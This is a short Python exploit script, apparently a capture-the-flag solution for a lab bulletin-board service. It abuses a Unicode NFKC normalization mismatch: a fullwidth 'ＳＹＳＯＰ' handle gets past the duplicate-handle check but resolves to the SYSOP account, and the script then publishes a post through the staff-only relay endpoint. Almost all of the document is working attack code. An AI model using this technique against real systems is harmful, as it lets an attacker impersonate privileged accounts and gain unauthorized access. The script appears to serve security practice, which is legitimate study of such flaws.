#!/usr/bin/env python3
"""CSC BBS 95 -- NFKC normalization confusion -> staff privileges (can_post).

The duplicate-handle check runs on the RAW handle (strip + casefold), but the
board/privilege lookup runs on the NFKC-NORMALIZED handle. So a fullwidth
handle slips past "HANDLE ALREADY LICENSED" and still resolves to board SYSOP.
"""
import json, urllib.request, http.cookiejar

B = "http://10.100.0.34:30008"
STAFF = "ＳＹＳＯＰ"      # "ＳＹＳＯＰ" -> NFKC -> "SYSOP"
APPROVED = "Hello, {{ name }}!"               # only body the relay will publish

def sess():
    cj = http.cookiejar.CookieJar()
    return urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def req(op, path, data=None, method=None, to=5):
    body, hdr = None, {}
    if data is not None:
        body = json.dumps(data).encode(); hdr["Content-Type"] = "application/json"
    r = urllib.request.Request(B + path, data=body, headers=hdr,
                               method=method or ("POST" if data is not None else "GET"))
    try:
        with op.open(r, timeout=to) as f:
            return f.status, f.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

if __name__ == "__main__":
    op = sess()
    print("raw SYSOP :", req(sess(), "/api/connect", {"user_id": "SYSOP"}))
    print("fullwidth :", req(op, "/api/connect", {"user_id": STAFF}))
    s, t = req(op, "/api/posts", {"subject": "x", "body": APPROVED})
    pid = json.loads(t)["id"]
    print("relay     :", req(op, f"/api/posts/{pid}/post", {})[0], "(202 = accepted; 403 without privesc)")
